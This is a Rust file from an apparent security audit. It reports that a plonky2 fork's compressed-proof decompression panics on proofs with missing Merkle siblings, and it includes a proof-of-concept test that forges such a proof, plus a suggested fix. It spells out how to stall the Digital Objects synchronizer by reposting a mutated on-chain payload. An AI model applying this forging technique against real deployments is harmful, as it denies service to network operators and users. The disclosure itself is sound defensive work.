//! # Finding G1 (Medium, affects Digital Objects only): decompressing an attacker's compressed plonky2 proof panics
//!
//! ## Where
//!
//! The plonky2 fork at `60e32369` (the rev pinned by both pod2 and digital-objects-network):
//! - `CompressedProofWithPublicInputs::decompress` (`plonky2/src/plonk/proof.rs` ~L188) calls
//!   `CompressedFriProof::decompress` (`plonky2/src/fri/proof.rs` ~L240), which calls
//!   `decompress_merkle_proofs` (`plonky2/src/hash/path_compression.rs` ~L56).
//! - `decompress_merkle_proofs` fills missing tree nodes with `*p.next().unwrap()` over the
//!   siblings that the compressed proof carries. The number of siblings in each Merkle proof
//!   comes from a length byte in the serialized proof (`read_merkle_proof`, `util/serialization`
//!   ~L405): nothing checks it against the tree height before decompression. A proof with too
//!   few siblings panics there.
//! - Shape validation (`validate_proof_with_pis_shape`) only runs in `verify`, on the
//!   *decompressed* proof, so it comes too late.
//!
//! The fork already turned one panic on this path into an error
//! (`get_inferred_elements` returns `fri_query_index missing from initial_trees_proofs`), but
//! not this one.
//!
//! The FRI query-round proofs are not absorbed into the Fiat–Shamir transcript, so changing
//! their siblings does not change the challenges or the query indices. An attacker can take
//! **any valid payload** (for example one already posted on chain), empty the siblings of its
//! compressed proof, and repost it. No proving is needed.
//!
//! ## Impact
//!
//! **Digital Objects:** `ProofParser::parse_blob` (`libs/payload/src/proof.rs`) reads the
//! compressed proof with `read_compressed_proof` and calls `decompress` on it in
//! `verify_shrunk_main_pod`. Neither the synchronizer
//! (`services/synchronizer/src/state_machine.rs`, `parse_blobs`) nor the relayer
//! (`services/relayer/src/api.rs`) catches panics around it.
//! - Synchronizer: a blob with such a proof panics while processing its block. After a
//!   restart it reprocesses the same block and panics again, so it stops advancing
//!   (scenario 5, severity medium). The archiver is affected if it verifies payloads the same
//!   way.
//! - Relayer: the panic is in a request handler. Tokio isolates it to that task, so this is
//!   at most a noisy error unless the relayer runs with `panic = "abort"`.
//!
//! **pod2:** not affected. pod2 never compresses or decompresses proofs: `MainPod` and
//! `EmptyPod` deserialize full proofs, and `verify` validates their shape before use.
//!
//! ## Suggested fix
//!
//! In the plonky2 fork, make `decompress_merkle_proofs` (and `CompressedFriProof::decompress`)
//! return an error instead of unwrapping, or validate the compressed proof's shape (sibling
//! counts per query) before decompressing. As defence in depth, wrap `parse_blob` in
//! `std::panic::catch_unwind` in the synchronizer and treat a panic as an invalid blob.

use plonky2::{
    field::types::Field,
    iop::witness::{PartialWitness, WitnessWrite},
    plonk::{circuit_data::CircuitConfig, proof::CompressedProofWithPublicInputs},
    util::serialization::{Buffer, Read, Write},
};

use crate::backends::plonky2::basetypes::{CircuitBuilder, C, D, F};

/// PoC: take a valid compressed proof, drop the siblings of its FRI initial-tree Merkle
/// proofs, round-trip it through the same byte format Digital Objects uses, and decompress it.
/// The deserializer accepts it and `decompress` panics instead of returning an error.
#[test]
fn poc_compressed_proof_decompress_panics() {
    // A tiny circuit: x * x = y, with y public.
    let mut builder = CircuitBuilder::new(CircuitConfig::standard_recursion_config());
    let x = builder.add_virtual_target();
    let y = builder.mul(x, x);
    builder.register_public_input(y);
    let data = builder.build::<C>();
    let mut pw = PartialWitness::new();
    pw.set_target(x, F::from_canonical_u64(7)).unwrap();
    let proof = data.prove(pw).unwrap();
    data.verify(proof.clone()).unwrap();

    let circuit_digest = data.verifier_only.circuit_digest;
    let compressed = proof.compress(&circuit_digest, &data.common).unwrap();
    let public_inputs = compressed.public_inputs.clone();

    // The honest compressed proof round-trips and decompresses.
    compressed
        .clone()
        .decompress(&circuit_digest, &data.common)
        .expect("honest compressed proof decompresses");

    // Attacker: empty every sibling list of the initial-tree Merkle proofs.
    let mut forged = compressed.proof;
    for initial in forged
        .opening_proof
        .query_round_proofs
        .initial_trees_proofs
        .values_mut()
    {
        for (_, merkle_proof) in initial.evals_proofs.iter_mut() {
            merkle_proof.siblings.clear();
        }
    }

    // Same byte format as `PayloadProof::{write_bytes, from_bytes}` in Digital Objects.
    let mut bytes = Vec::new();
    bytes.write_compressed_proof(&forged).unwrap();
    let mut buffer = Buffer::new(&bytes);
    let read_back = buffer
        .read_compressed_proof::<F, C, D>(&data.common)
        .expect("deserializer accepts the truncated proof");

    let forged = CompressedProofWithPublicInputs {
        proof: read_back,
        public_inputs,
    };
    let result = std::panic::catch_unwind(std::panic::AssertUnwindSafe(|| {
        forged.decompress(&circuit_digest, &data.common)
    }));
    assert!(
        result.is_err(),
        "decompress returned instead of panicking: {:?}",
        result.map(|r| r.is_ok())
    );
}
